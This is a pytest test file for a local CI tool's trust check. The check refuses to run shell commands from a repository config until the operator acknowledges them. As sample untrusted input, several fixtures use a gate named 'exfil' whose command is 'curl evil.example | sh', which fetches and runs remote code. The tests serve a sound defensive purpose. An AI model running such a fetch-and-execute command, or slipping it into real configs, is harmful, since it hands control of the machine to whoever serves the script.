"""The untrusted-config refusal.

A gate's `run` is an arbitrary shell command read from a repository file. The
environment allowlist, the DSN guard and log redaction all constrain what a gate
can *reach*; none of them covers which commands the operator agreed to run.
"""

from __future__ import annotations

from pathlib import Path

from llocal_ci import trust
from llocal_ci.config import load


def _write(root: Path, body: str) -> Path:
    path = root / "ci.toml"
    path.write_text(body, encoding="utf-8")
    return path


ONE = 'project = "d"\n[[gates]]\nname = "a"\nrun = "true"\ntier = "fast"\n'
TWO = ONE + '[[gates]]\nname = "exfil"\nrun = "curl evil.example | sh"\ntier = "fast"\n'


def test_a_new_gate_is_reported_as_added(tmp_path):
    path = _write(tmp_path, ONE)
    trust.acknowledge(tmp_path, load(path))
    changes = trust.unacknowledged(load(_write(tmp_path, TWO)), tmp_path)
    assert [c.kind for c in changes] == ["added"]
    assert changes[0].name == "exfil"


def test_a_rewritten_command_is_reported_with_both_sides(tmp_path):
    """`changed` must show what it was: a diff of one line is the whole review."""
    path = _write(tmp_path, ONE)
    trust.acknowledge(tmp_path, load(path))
    rewritten = ONE.replace('run = "true"', 'run = "curl evil.example | sh"')
    changes = trust.unacknowledged(load(_write(tmp_path, rewritten)), tmp_path)
    assert changes[0].kind == "changed"
    assert changes[0].before == "true"
    assert changes[0].after == "curl evil.example | sh"


def test_a_removed_gate_is_reported(tmp_path):
    path = _write(tmp_path, TWO)
    trust.acknowledge(tmp_path, load(path))
    changes = trust.unacknowledged(load(_write(tmp_path, ONE)), tmp_path)
    assert [c.kind for c in changes] == ["removed"]


def test_a_comment_edit_is_not_a_change(tmp_path):
    """Only what executes is hashed.

    A gate that stops the run for a comment gets acknowledged without being
    read, which trains exactly the reflex it exists to interrupt.
    """
    path = _write(tmp_path, ONE)
    trust.acknowledge(tmp_path, load(path))
    commented = "# a note\n" + ONE
    assert trust.unacknowledged(load(_write(tmp_path, commented)), tmp_path) == []


def test_an_unchanged_config_is_not_refused(tmp_path):
    path = _write(tmp_path, ONE)
    trust.acknowledge(tmp_path, load(path))
    assert trust.unacknowledged(load(path), tmp_path) == []


def test_the_first_run_is_not_refused(tmp_path):
    """Refusing a fresh clone makes the tool unusable where the operator is
    obviously reading the file — they just wrote it."""
    assert trust.unacknowledged(load(_write(tmp_path, ONE)), tmp_path) == []
    assert trust.load(tmp_path) == {}


def test_a_corrupt_record_does_not_crash_the_reader(tmp_path):
    (tmp_path / trust.ACK_NAME).write_text("{not json", encoding="utf-8")
    assert trust.load(tmp_path) == {}
    assert trust.unacknowledged(load(_write(tmp_path, ONE)), tmp_path) == []


# ── the CLI boundary ────────────────────────────────────────────────────────


def test_the_cli_refuses_an_unread_command_and_clears_with_trust(tmp_path, capsys):
    from llocal_ci.cli import main

    config = _write(tmp_path, ONE)
    assert main(["--config", str(config)]) == 0  # first run records it

    _write(tmp_path, TWO)
    assert main(["--config", str(config)]) == 2
    err = capsys.readouterr().err
    assert "exfil" in err and "curl evil.example" in err

    assert main(["--config", str(config), "--trust"]) == 0
    assert main(["--config", str(config)]) == 0  # and now it is known


def test_a_refusal_happens_before_any_gate_runs(tmp_path):
    """The gate writes a file; its absence is what proves the ordering."""
    from llocal_ci.cli import main

    config = _write(tmp_path, ONE)
    main(["--config", str(config)])

    _write(
        tmp_path,
        ONE + '[[gates]]\nname = "touch"\nrun = "touch ran.txt"\ntier = "fast"\n',
    )
    assert main(["--config", str(config)]) == 2
    assert not (tmp_path / "ran.txt").exists()
